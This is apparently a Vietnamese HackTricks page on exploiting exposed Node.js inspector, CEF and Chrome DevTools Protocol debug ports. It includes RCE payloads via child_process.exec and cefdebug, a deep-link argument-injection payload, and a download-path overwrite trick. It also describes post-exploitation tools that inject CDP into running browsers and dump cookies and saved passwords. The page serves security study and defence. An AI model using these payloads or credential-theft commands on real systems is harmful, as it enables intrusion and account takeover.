# <span class="translation-source-anchor" id="node-inspectorcef-debug-abuse"></span>Lạm dụng trình kiểm tra Node/ gỡ lỗi CEF

{{#include ../../banners/hacktricks-training.md}}

Các ví dụ thực tiễn trước đây bao gồm hướng dẫn Multimaster và cuộc tấn công trình gỡ lỗi Visual Studio Code CVE-2019-1414; hãy dùng chúng làm bối cảnh theo phiên bản, thay vì cho rằng mọi mục tiêu Electron hoặc Chromium hiện tại đều có cùng các khả năng.<sup>[[1]](#references)[[3]](#references)</sup>

## <span class="translation-source-anchor" id="basic-information"></span>Thông tin cơ bản

[Theo tài liệu](https://nodejs.org/learn/getting-started/debugging): Khi được khởi chạy với tùy chọn `--inspect`, một tiến trình Node.js sẽ lắng nghe kết nối từ ứng dụng khách gỡ lỗi. Theo **mặc định**, tiến trình sẽ lắng nghe tại máy chủ và cổng **`127.0.0.1:9229`**. Mỗi tiến trình cũng được gán một **UUID** **duy nhất**.<sup>[[4]](#references)</sup>

Ứng dụng khách kiểm tra phải biết và chỉ định địa chỉ máy chủ, cổng và UUID để kết nối. URL đầy đủ sẽ trông giống như `ws://127.0.0.1:9229/0f2c936f-b1cd-4ac9-aab3-f63b0f33d55e`.<sup>[[4]](#references)</sup>

> [!WARNING]
> Vì **trình gỡ lỗi có toàn quyền truy cập vào môi trường thực thi Node.js**, tác nhân độc hại có thể kết nối tới cổng này có khả năng thực thi mã tùy ý thay mặt tiến trình Node.js (**có nguy cơ leo thang đặc quyền**).<sup>[[4]](#references)</sup>

Có một số cách để khởi chạy trình kiểm tra:<sup>[[4]](#references)</sup>

```bash
node --inspect app.js #Will run the inspector in port 9229
node --inspect=4444 app.js #Will run the inspector in port 4444
node --inspect=0.0.0.0:4444 app.js #Will run the inspector all ifaces and port 4444
node --inspect-brk=0.0.0.0:4444 app.js #Will run the inspector all ifaces and port 4444
# --inspect-brk also pauses at the start of the user script

node --inspect --inspect-port=0 app.js #Will run the inspector in a random port
# Note that using "--inspect-port" without "--inspect" or "--inspect-brk" won't run the inspector
```

Khi khởi chạy một tiến trình đang được kiểm tra, nội dung tương tự như sau sẽ xuất hiện:<sup>[[4]](#references)</sup>

```
Debugger ending on ws://127.0.0.1:9229/45ea962a-29dd-4cdd-be08-a6827840553d
For help, see: https://nodejs.org/en/docs/inspector
```

Các tiến trình dựa trên **CEF** (**Chromium Embedded Framework**) có thể mở trình gỡ lỗi bằng tùy chọn `--remote-debugging-port=9222`. Thao tác này mở trình duyệt thông qua [**Giao thức Chrome DevTools**](https://chromedevtools.github.io/devtools-protocol/) thay vì trình kiểm tra Node.js, vì vậy theo mặc định, các tải trọng dựa trên `process` của Node.js không thể áp dụng trực tiếp.<sup>[[2]](#references)[[5]](#references)</sup>

Khi khởi chạy một trình duyệt đang được gỡ lỗi, nội dung tương tự như sau sẽ xuất hiện:<sup>[[2]](#references)[[5]](#references)</sup>

```
DevTools listening on ws://127.0.0.1:9222/devtools/browser/7d7aa9d9-7c61-4114-b4c6-fcf5c35b4369
```

### <span class="translation-source-anchor" id="enumerating-and-driving-a-cdp-endpoint"></span>Liệt kê và điều khiển một điểm cuối CDP

Các điểm cuối khám phá HTTP phân biệt WebSocket của **trình duyệt** với WebSocket của từng **mục tiêu** (tab, worker, tiện ích, v.v.). Truy vấn `/json/version` để lấy điểm cuối trình duyệt và `/json/list` để lấy các mục tiêu; sau đó có thể điều khiển trực tiếp các giá trị `webSocketDebuggerUrl` được trả về bằng các thông điệp kiểu JSON-RPC của CDP.<sup>[[5]](#references)</sup>

```bash
# Browser metadata and browser-level WebSocket
curl -s http://127.0.0.1:9222/json/version | jq

# Pages/workers and their target-level WebSockets
curl -s http://127.0.0.1:9222/json/list |
  jq '.[] | {id, type, title, url, webSocketDebuggerUrl}'

BROWSER_WS=$(curl -s http://127.0.0.1:9222/json/version | jq -r .webSocketDebuggerUrl)
PAGE_WS=$(curl -s http://127.0.0.1:9222/json/list | jq -r '[.[] | select(.type=="page")][0].webSocketDebuggerUrl')
```

Ví dụ, kết nối bằng `websocat "$BROWSER_WS"` rồi gửi `{"id":1,"method":"Target.getTargets"}` hoặc `{"id":2,"method":"Storage.getCookies"}`. Trên mục tiêu trang (`websocat "$PAGE_WS"`), `Runtime.evaluate` thực thi trong trình kết xuất trang đó và `Page.captureScreenshot` trả về ảnh chụp màn hình được mã hóa base64. `document.cookie` không thể tiết lộ cookie `HttpOnly`, trong khi `Storage.getCookies` yêu cầu trình duyệt cung cấp kho cookie của nó.<sup>[[5]](#references)</sup>

```json
{"id":3,"method":"Runtime.evaluate","params":{"expression":"({url:location.href,title:document.title,cookie:document.cookie})","returnByValue":true}}
{"id":4,"method":"Page.captureScreenshot","params":{"format":"png"}}
```

### Trình duyệt, WebSocket và chính sách cùng nguồn <a href="#browsers-websockets-and-same-origin-policy" id="browsers-websockets-and-same-origin-policy"></a>

Các trang web mở trong trình duyệt có thể gửi yêu cầu WebSocket và HTTP theo mô hình bảo mật của trình duyệt. Cần có một **kết nối HTTP ban đầu** để **lấy mã định danh phiên gỡ lỗi duy nhất**. **Chính sách cùng nguồn** **ngăn** các trang web tạo được **kết nối HTTP này**. Để tăng cường bảo mật trước [**các cuộc tấn công DNS rebinding**](https://en.wikipedia.org/wiki/DNS_rebinding), Node.js xác minh rằng các **tiêu đề 'Host'** của kết nối phải chỉ định chính xác một **địa chỉ IP** hoặc **`localhost`** .<sup>[[4]](#references)</sup>

> [!TIP]
> Biện pháp **bảo mật này ngăn khai thác trình kiểm tra** để chạy mã chỉ bằng cách **gửi một yêu cầu HTTP** (điều có thể thực hiện bằng cách khai thác lỗ hổng SSRF).<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="starting-inspector-in-running-processes"></span>Khởi chạy trình kiểm tra trong các tiến trình đang chạy

Bạn có thể gửi **tín hiệu SIGUSR1** đến một tiến trình nodejs đang chạy để khiến tiến trình đó **khởi chạy trình kiểm tra** trên cổng mặc định. Tuy nhiên, hãy lưu ý rằng bạn cần có đủ quyền, vì vậy việc này có thể cấp cho bạn **quyền truy cập đặc quyền vào thông tin bên trong tiến trình** nhưng không trực tiếp nâng cao đặc quyền.<sup>[[4]](#references)</sup>

```bash
kill -s SIGUSR1 <nodejs-ps>
# After an URL to access the debugger will appear. e.g. ws://127.0.0.1:9229/45ea962a-29dd-4cdd-be08-a6827840553d
```

> [!TIP]
> Điều này hữu ích trong các bộ chứa vì **tắt tiến trình rồi khởi động một tiến trình mới** với `--inspect` là **không thể thực hiện** , vì **bộ chứa** sẽ bị **kết thúc** cùng với tiến trình.<sup>[[6]](#references)</sup>

### <span class="translation-source-anchor" id="connect-to-inspectordebugger"></span>Kết nối với trình kiểm tra/trình gỡ lỗi

Để kết nối với **trình duyệt dựa trên Chromium**, có thể truy cập URL `chrome://inspect` hoặc `edge://inspect` tương ứng cho Chrome hoặc Edge. Khi nhấp vào nút Configure, cần đảm bảo rằng **máy chủ đích và cổng** được liệt kê chính xác. Hình ảnh minh họa một ví dụ về thực thi mã từ xa (RCE):<sup>[[2]](#references)[[4]](#references)</sup>

![Sau đó, một URL để truy cập trình gỡ lỗi sẽ xuất hiện. Ví dụ: ws://127.0.0.1:9229/45ea962a-29dd-4cdd-be08-a6827840553d - Kết nối với trình kiểm tra/trình gỡ lỗi: Để kết nối với trình duyệt dựa trên Chromium,...](<../../images/image (674).png>)

Bạn có thể dùng **dòng lệnh** để kết nối với trình gỡ lỗi/trình kiểm tra bằng cách:<sup>[[2]](#references)[[4]](#references)</sup>

```bash
node inspect <ip>:<port>
node inspect 127.0.0.1:9229
# RCE example from debug console
debug> exec("process.mainModule.require('child_process').exec('/Applications/iTerm.app/Contents/MacOS/iTerm2')")
```

Công cụ [**https://github.com/taviso/cefdebug**](https://github.com/taviso/cefdebug) cho phép **tìm các trình kiểm tra** đang chạy cục bộ và **chèn mã** vào chúng.<sup>[[2]](#references)</sup>

```bash
#List possible vulnerable sockets
./cefdebug.exe
#Check if possibly vulnerable
./cefdebug.exe --url ws://127.0.0.1:3585/5a9e3209-3983-41fa-b0ab-e739afc8628a --code "process.version"
#Exploit it
./cefdebug.exe --url ws://127.0.0.1:3585/5a9e3209-3983-41fa-b0ab-e739afc8628a --code "process.mainModule.require('child_process').exec('calc')"
```

> [!TIP]
> Lưu ý rằng **các khai thác RCE trên NodeJS sẽ không hoạt động** nếu kết nối với trình duyệt qua [**Giao thức Chrome DevTools**](https://chromedevtools.github.io/devtools-protocol/) (bạn cần xem API để tìm những điều thú vị có thể thực hiện với giao thức này).<sup>[[2]](#references)[[5]](#references)</sup>

## <span class="translation-source-anchor" id="rce-in-nodejs-debuggerinspector"></span>RCE trong trình gỡ lỗi/trình kiểm tra NodeJS

> [!TIP]
> Nếu bạn truy cập trang này để tìm hiểu cách lấy [**RCE từ một lỗ hổng XSS trong Electron, hãy xem trang này.**](../../desktop-application-security/electron-desktop-apps/index.html)

Một số cách phổ biến để đạt được **RCE** khi bạn có thể **kết nối** với **trình kiểm tra** của Node là dùng những cách như sau (có vẻ những cách này **sẽ không hoạt động khi kết nối qua Giao thức Chrome DevTools**):<sup>[[2]](#references)</sup>

```javascript
process.mainModule.require("child_process").exec("calc")
window.appshell.app.openURLInDefaultBrowser("c:/windows/system32/calc.exe")
require("child_process").spawnSync("calc.exe")
Browser.open(JSON.stringify({ url: "c:\\windows\\system32\\calc.exe" }))
```

## <span class="translation-source-anchor" id="chrome-devtools-protocol-payloads"></span>Payload cho Giao thức Chrome DevTools

Bạn có thể xem API tại đây: [https://chromedevtools.github.io/devtools-protocol/](https://chromedevtools.github.io/devtools-protocol/).<sup>[[5]](#references)</sup>
Trong phần này, tôi chỉ liệt kê những cách thú vị mà tôi thấy mọi người đã dùng để khai thác giao thức này.

### <span class="translation-source-anchor" id="chrome-136-default-profile-restriction"></span>Hạn chế với hồ sơ mặc định từ Chrome 136 trở lên

Kể từ **Chrome 136**, Chrome bỏ qua `--remote-debugging-port` và `--remote-debugging-pipe` khi chúng nhắm đến **thư mục dữ liệu Chrome mặc định**. Phải dùng tùy chọn này cùng với `--user-data-dir` không theo mặc định; khóa mã hóa riêng và trạng thái trình duyệt biệt lập của thư mục này ngăn kỹ thuật đơn giản dựa trên cờ làm lộ hồ sơ thông thường đã xác thực của người dùng. Không nên mặc định rằng hạn chế riêng của Chrome này cũng áp dụng cho các bản Chrome cũ hơn, Chrome for Testing, ứng dụng Electron/CEF hoặc các biến thể Chromium khác nếu chưa xác minh.<sup>[[14]](#references)</sup>

```bash
# Valid current-Chrome debugging setup, but this is a new isolated profile
google-chrome --remote-debugging-port=9222 --user-data-dir=/tmp/chrome-cdp-lab
```

Vì vậy, việc thấy một tiến trình Chrome hiện đang chạy chỉ được khởi chạy với `--remote-debugging-port` **không** chứng minh CDP đã được kích hoạt. Hãy xác nhận trình nghe và `/json/version`, đồng thời xác định hồ sơ nào thực sự đang được dùng.<sup>[[14]](#references)</sup>

### <span class="translation-source-anchor" id="parameter-injection-via-deep-links"></span>Chèn tham số qua liên kết sâu

Trong [**CVE-2021-38112**](https://rhinosecuritylabs.com/aws/cve-2021-38112-aws-workspaces-rce/), Rhino Security phát hiện một ứng dụng dựa trên CEF đã **đăng ký một URI tùy chỉnh** trong hệ thống (workspaces://index.html) nhận toàn bộ URI rồi **khởi chạy ứng dụng dựa trên CEF** với cấu hình được tạo một phần từ URI đó.<sup>[[8]](#references)</sup>

Người ta phát hiện các tham số URI đã được giải mã URL rồi dùng để khởi chạy ứng dụng cơ bản dựa trên CEF, cho phép người dùng **chèn** cờ **`--gpu-launcher`** vào **dòng lệnh** và thực thi các lệnh tùy ý.<sup>[[8]](#references)</sup>

Do đó, một tải trọng như sau:

```
workspaces://anything%20--gpu-launcher=%22calc.exe%22@REGISTRATION_CODE
```

sẽ thực thi calc.exe.<sup>[[8]](#references)</sup>

### <span class="translation-source-anchor" id="overwrite-files"></span>Ghi đè tệp

Thay đổi thư mục nơi **các tệp đã tải xuống sẽ được lưu** rồi tải một tệp xuống để **ghi đè** **mã nguồn** thường dùng của ứng dụng bằng **mã độc** của bạn.<sup>[[5]](#references)[[6]](#references)</sup>

```javascript
ws = new WebSocket(url) //URL of the chrome devtools service
ws.send(
  JSON.stringify({
    id: 42069,
    method: "Browser.setDownloadBehavior",
    params: {
      behavior: "allow",
      downloadPath: "/code/",
    },
  })
)
```

### <span class="translation-source-anchor" id="webdriver-rce-and-exfiltration"></span>RCE và đánh cắp dữ liệu qua WebDriver

STAR Labs đã chứng minh rằng các dịch vụ WebDriver/CDP bị lộ có thể cho phép đọc tệp tùy ý và thực thi mã từ xa (RCE); trong một số cấu hình, DNS rebinding có thể hoàn tất chuỗi khai thác.<sup>[[9]](#references)</sup>

Dịch vụ WebDriver của ChromeDriver khác với Chrome DevTools/CDP. Khả năng [`goog:chromeOptions.binary`](https://developer.chrome.com/docs/chromedriver/capabilities) của nó chỉ định tệp thực thi trình duyệt được khởi chạy cho một phiên mới. Nếu một bên gọi không có đặc quyền có thể truy cập dịch vụ ChromeDriver chạy với quyền root và gửi một phiên kèm đường dẫn tệp thực thi do bên gọi kiểm soát, quá trình khởi chạy đó có thể vượt qua ranh giới đặc quyền của dịch vụ. Phản hồi `/sessions` trống không xác định được liệu có thể tạo phiên mới hay không. Trước khi kết luận đường khai thác này có thể sử dụng, hãy kiểm tra chủ sở hữu tiến trình, khả năng truy cập thực tế của trình nghe, quyền cấp phép phiên, quyền truy cập tệp thực thi và cơ chế cô lập; chỉ riêng tên tiến trình hoặc cổng thường dùng là chưa đủ. [Hướng dẫn bảo mật của Google](https://developer.chrome.com/docs/chromedriver/security-considerations) khuyến nghị chạy ChromeDriver bằng tài khoản không có đặc quyền. Việc liệt kê thụ động không nên tạo phiên WebDriver.

Để xem thêm các trường hợp lịch sử về tự động hóa trình duyệt và bảo mật Chromium, hãy tham khảo bài viết của Counter về WebDriver và các vấn đề 773, 1742, 1944 của Project Zero.<sup>[[10]](#references)[[11]](#references)[[12]](#references)[[13]](#references)</sup>

### <span class="translation-source-anchor" id="enabling-cdp-inside-a-live-chromium-process"></span>Bật CDP bên trong một tiến trình Chromium đang chạy

Giới hạn hồ sơ mặc định của Chrome chỉ chặn phương thức kích hoạt bằng dòng lệnh. Khi có đủ quyền truy cập với cùng người dùng để thao tác tiến trình trình duyệt, CDP-Enabler [**nguyên bản**](https://github.com/deathflamingo/CDP-Enabler) và [**CDP-Enable-BOF**](https://github.com/kingofthenops/CDP-Enable-BOF) của Cobalt Strike gọi `content::DevToolsAgentHost::StartRemoteDebuggingServer` không được Chromium xuất, bên trong tiến trình `chrome.exe` hoặc `msedge.exe` đang chạy. Do đó, điểm cuối thuộc về hồ sơ thực, giữ nguyên các thẻ, tiện ích mở rộng, cookie và trạng thái xác thực của hồ sơ.<sup>[[15]](#references)[[16]](#references)[[18]](#references)</sup>

Với các tiến trình Chrome/Edge x64 thông thường, BOF tìm cửa sổ trình duyệt và `chrome.dll`/`msedge.dll` đã được tải, quét PE từ xa để tìm các chữ ký có mặt nạ, cấp phát các stub và một khối ngữ cảnh, tạm thời thay thế thủ tục cửa sổ, rồi điều phối lệnh gọi cuối cùng trên **luồng giao diện người dùng** của trình duyệt. Các đầu vào thời gian chạy liên quan là `StartRemoteDebuggingServer`, `operator new` của Chromium, `TCPServerSocketFactory::CreateForHttpServer` và vtable của factory. Quá trình thực thi sẽ dừng nếu bất kỳ chữ ký bắt buộc nào không khớp duy nhất.<sup>[[15]](#references)[[16]](#references)</sup>

BOF chấp nhận chế độ trình duyệt và cổng tùy chọn. Sau đó, tập lệnh trợ giúp có thể xác minh điểm cuối và thu thập cookie; `chrome-iso` là một nhánh riêng dành cho ranh giới Cô lập Tiến trình của Chrome trên Windows.<sup>[[16]](#references)</sup>

```text
cdp-enable chrome
cdp-enable edge 9301
cdp-enable chrome-iso
python .\grab_cookies.py --port 9222 --output cookies.json
```

Nhánh `chrome-iso` chỉ sử dụng các handle có quyền bị giới hạn truy vấn tới tiến trình bị cô lập. Nó xác định `chrome.dll` đã cài đặt có kích thước ảnh PE khớp với tiến trình đang chạy, phân giải các ký hiệu từ ảnh cục bộ đó, và sử dụng cơ chế điều phối `WindowImpl` của Chromium cùng với `WM_COPYDATA` đồng bộ và một hook User32 nằm trong ảnh hiện có để tiếp cận luồng giao diện người dùng.<sup>[[16]](#references)</sup>

> [!WARNING]
> Đây là kỹ thuật **thao túng tiến trình trình duyệt sau khi xâm nhập** , không phải cách vượt qua mạng không cần xác thực. Kỹ thuật này phụ thuộc vào phiên bản bản dựng vì các ký hiệu C++ liên quan không được xuất và có thể thay đổi sau khi trình duyệt cập nhật.<sup>[[15]](#references)[[16]](#references)[[18]](#references)</sup>

#### <span class="translation-source-anchor" id="refreshing-signatures-after-browser-updates"></span>Làm mới chữ ký sau khi trình duyệt cập nhật

Sử dụng đúng phiên bản `chrome.dll` hoặc `msedge.dll` được cài trên mục tiêu cùng với tệp PDB tương ứng. `symchk.exe` trong Windows SDK sẽ tải xuống các ký hiệu; sau đó, các tập lệnh trong kho lưu trữ sẽ xác định vị trí của `StartRemoteDebuggingServer`, suy ra các đầu vào của bộ cấp phát/bộ tạo socket hoặc xác thực mọi chữ ký được nhúng trong BOF.<sup>[[16]](#references)[[18]](#references)</sup>

```powershell
# Run from a directory containing the exact target DLL
& 'C:\Program Files (x86)\Windows Kits\10\Debuggers\x64\symchk.exe' /v chrome.dll /s 'srv*C:\symbols*https://chromium-browser-symsrv.commondatastorage.googleapis.com'
symchk /v /ocx edge-symchk.txt /s 'SRV*C:\symbols*https://msdl.microsoft.com/download/symbols' .\msedge.dll

python .\find_start_server.py .\chrome.dll 'C:\symbols\...\chrome.dll.pdb'
python .\find_cdp_inputs.py .\chrome.dll 'C:\symbols\...\chrome.dll.pdb'
python .\find_cdp_inputs.py .\chrome.dll --validate-bof-signatures
```

Không được thay kết quả không có kết quả khớp hoặc có nhiều kết quả khớp bằng một địa chỉ tùy tiện. Nếu mẫu đã biết của `operator new` hoặc `CreateForHttpServer` thay đổi quá nhiều để tạo mặt nạ mới, hãy dùng `pe_signature_finder.py` cùng PDB để kiểm tra ký hiệu đó và suy ra một chuỗi byte duy nhất trong mô-đun mục tiêu.<sup>[[16]](#references)[[18]](#references)</sup>

#### <span class="translation-source-anchor" id="authenticated-browser-extraction-with-cdp-toolkit"></span>Trích xuất dữ liệu từ trình duyệt đã xác thực bằng CDP Toolkit

Kỹ thuật này không giải mã App-Bound Encryption (ABE) ngoại tuyến hay loại bỏ liên kết với thiết bị. Thay vào đó, kỹ thuật xem trình duyệt hợp pháp như một **bộ giải mã và proxy tương tác đã xác thực**: `Storage.getCookies` yêu cầu trình duyệt đang hoạt động cung cấp kho cookie, còn các quy trình điều hướng/ghi hình màn hình giữ các yêu cầu, dữ liệu lưu trữ, xác thực doanh nghiệp và hành vi gắn với thiết bị bên trong trình duyệt hiện có của nạn nhân.<sup>[[17]](#references)[[18]](#references)</sup>

Sau khi định tuyến bộ lắng nghe CDP trên loopback qua điểm trung chuyển của người vận hành, [**CDP Toolkit**](https://github.com/kingofthenops/CDP-toolkit) có thể liệt kê và thu thập các tạo tác phổ biến.<sup>[[17]](#references)[[18]](#references)</sup>

```powershell
pip install -e .
cdptk discover --cdp-endpoint http://127.0.0.1:9222
cdptk tabs list --cdp-endpoint http://127.0.0.1:9222
cdptk cookies dump --cdp-endpoint http://127.0.0.1:9222 --out cookies.json
cdptk tabs screenshot 1 --cdp-endpoint http://127.0.0.1:9222 --out tab.png
cdptk history search azure --cdp-endpoint http://127.0.0.1:9222 --limit 50
cdptk bookmarks list --cdp-endpoint http://127.0.0.1:9222 --out bookmarks.json
cdptk saved-passwords list --cdp-endpoint http://127.0.0.1:9222
cdptk extensions list --cdp-endpoint http://127.0.0.1:9222
```

`discover`, `tabs list`, `cookies dump` và `tabs screenshot` chủ yếu là các trình bao bọc quanh `/json/version`, danh sách mục tiêu, `Storage.getCookies` và `Page.captureScreenshot`. Trong khi đó, lịch sử, dấu trang, tiện ích mở rộng và siêu dữ liệu mật khẩu cần một mục tiêu WebUI `chrome://`/`edge://` tạm thời: bộ công cụ chờ giao diện hiển thị, kiểm tra mô hình hoặc DOM, thu thập kết quả, rồi đóng mục tiêu đó.<sup>[[17]](#references)[[18]](#references)</sup>

`saved-passwords dump` tiến thêm một bước: mở nguồn gốc đăng nhập thực đã lưu, đặt tiêu điểm vào trường thông tin xác thực, chọn gợi ý tự động điền gốc bằng các sự kiện đầu vào CDP rồi đọc các giá trị đã điền. Nguồn gốc/cổng/đường dẫn phải khớp chặt chẽ với phạm vi mật khẩu đã lưu; chế độ hiển thị là mặc định đáng tin cậy vì cửa sổ bật lên gợi ý là giao diện gốc của trình duyệt.<sup>[[17]](#references)[[18]](#references)</sup>

Để tương tác trực tiếp, `browser-takeover screencast` truyền các khung hình và gửi dữ liệu đầu vào đến một mục tiêu thực (bao gồm cả chế độ chạy nền hoặc ngoài màn hình). `browser-takeover proxy` thay vào đó tiếp nhận `CONNECT` HTTP và HTTPS trên máy cục bộ rồi thực hiện các yêu cầu đến máy chủ thượng nguồn thông qua các mục tiêu Chrome ẩn, và chuyển sang dùng thẻ nền khi không có mục tiêu ẩn; điều này bảo toàn ngữ cảnh mạng/xác thực của nạn nhân nhưng kém trung thực hơn với các ứng dụng phía máy khách phức tạp vì trình duyệt của người điều khiển sẽ hiển thị nội dung được trả về.<sup>[[17]](#references)[[18]](#references)</sup>

Để phát hiện, đừng chỉ dựa vào dữ liệu đo từ xa dòng lệnh `--remote-debugging-*`: hãy tương quan cả các handle bất thường và thao tác bộ nhớ nhắm vào tiến trình trình duyệt (`PROCESS_VM_OPERATION`, `PROCESS_VM_WRITE`, tạo luồng), tiêm DLL và các socket lắng nghe loopback bất thường thuộc sở hữu của Chrome/Edge.<sup>[[15]](#references)</sup>

### <span class="translation-source-anchor" id="post-exploitation"></span>Hậu khai thác

Trong môi trường thực tế và **sau khi xâm nhập** một PC của người dùng chạy trình duyệt dựa trên Chromium, một kỹ thuật từng được sử dụng là khởi chạy lại trình duyệt với tính năng gỡ lỗi được bật và chuyển tiếp cổng loopback. Cách này có thể làm lộ trạng thái duyệt web của nạn nhân trên các sản phẩm/bản dựng vẫn chấp nhận hồ sơ được chọn, nhưng Chrome 136 trở lên sẽ không áp dụng cách này với thư mục dữ liệu mặc định.<sup>[[7]](#references)[[14]](#references)</sup>

Lệnh khởi chạy lại ban đầu được giữ bên dưới dành cho các mục tiêu cũ/phiên bản cụ thể. Lệnh thứ hai là cách dùng được hỗ trợ với Chrome hiện tại, nhưng tạo hồ sơ biệt lập thay vì mở lại trạng thái đã xác thực thông thường của nạn nhân.<sup>[[7]](#references)[[14]](#references)</sup>

```powershell
# Historical: verify whether the target actually honors it
Start-Process "Chrome" "--remote-debugging-port=9222 --restore-last-session"

# Current Chrome: CDP works, but against a new profile
Start-Process "Chrome" "--remote-debugging-port=9222 --user-data-dir=$env:TEMP\chrome-cdp"
```

Để tìm hiểu về kỹ thuật khởi chạy lại Chromium, tiện ích mở rộng và CDP dành riêng cho macOS, xem [Tiêm mã vào Chromium trên macOS](../../macos-hardening/macos-security-and-privilege-escalation/macos-proces-abuse/macos-chromium-injection.md).



## <span class="translation-source-anchor" id="references"></span>Tài liệu tham khảo

- [1] [HackTheBox - Multimaster (IppSec)](https://www.youtube.com/watch?v=iwR746pfTEc&t=6345s)
- [2] [taviso/cefdebug - Công cụ kiểm tra và khai thác trình gỡ lỗi CEF/Chromium](https://github.com/taviso/cefdebug)
- [3] [CVE-2019-1414: Thực thi mã từ xa trong Visual Studio Code thông qua trình gỡ lỗi Chrome DevTools](https://iwantmore.pizza/posts/cve-2019-1414.html)
- [4] [Hướng dẫn gỡ lỗi Node.js - Bắt đầu](https://nodejs.org/learn/getting-started/debugging)
- [5] [Giao thức Chrome DevTools](https://chromedevtools.github.io/devtools-protocol/)
- [6] [Bài viết phân tích corCTF 2021 - saasme (Larry Yuan)](https://larry.science/post/corctf-2021/#saasme-2-solves)
- [7] [Hậu khai thác: Lạm dụng tính năng gỡ lỗi của Chrome để quan sát và điều khiển từ xa các phiên duyệt web](https://embracethered.com/blog/posts/2020/chrome-spy-remote-control/)
- [8] [CVE-2021-38112: Thực thi mã từ xa trong AWS WorkSpaces](https://rhinosecuritylabs.com/aws/cve-2021-38112-aws-workspaces-rce/)
- [9] [Bạn đang nói chuyện với tôi à? - RCE qua WebDriver bằng DNS rebinding và CDP (STAR Labs)](https://starlabs.sg/blog/2021/04-you-talking-to-me/)
- [10] [Đối phó WebDriver - Từ bot đến RCE](https://medium.com/@knownsec404team/counter-webdriver-from-bot-to-rce-b5bfb309d148)
- [11] [Sự cố 773 của Google Project Zero (trình theo dõi lỗi Chromium)](https://bugs.chromium.org/p/project-zero/issues/detail?id=773)
- [12] [Sự cố 1742 của Google Project Zero (trình theo dõi lỗi Chromium)](https://bugs.chromium.org/p/project-zero/issues/detail?id=1742)
- [13] [Sự cố 1944 của Google Project Zero (trình theo dõi lỗi Chromium)](https://bugs.chromium.org/p/project-zero/issues/detail?id=1944)
- [14] [Các thay đổi đối với công tắc gỡ lỗi từ xa nhằm tăng cường bảo mật - Chrome dành cho nhà phát triển](https://developer.chrome.com/blog/remote-debugging-port)
- [15] [Đưa CDP vào trình duyệt Edge đang chạy: Tìm hiểu sâu về khả năng đo lường thiết bị trình duyệt trong thời gian chạy](https://deathflamingo.com/blog/cdp_enabler/)
- [16] [kingofthenops/CDP-Enable-BOF](https://github.com/kingofthenops/CDP-Enable-BOF)
- [17] [kingofthenops/CDP-toolkit](https://github.com/kingofthenops/CDP-toolkit)
- [18] [SpecterOps - Sự trở lại của Quái vật Cookie](https://specterops.io/blog/2026/08/13/chrome-devtools-protocol-cookie-theft/)
{{#include ../../banners/hacktricks-training.md}}
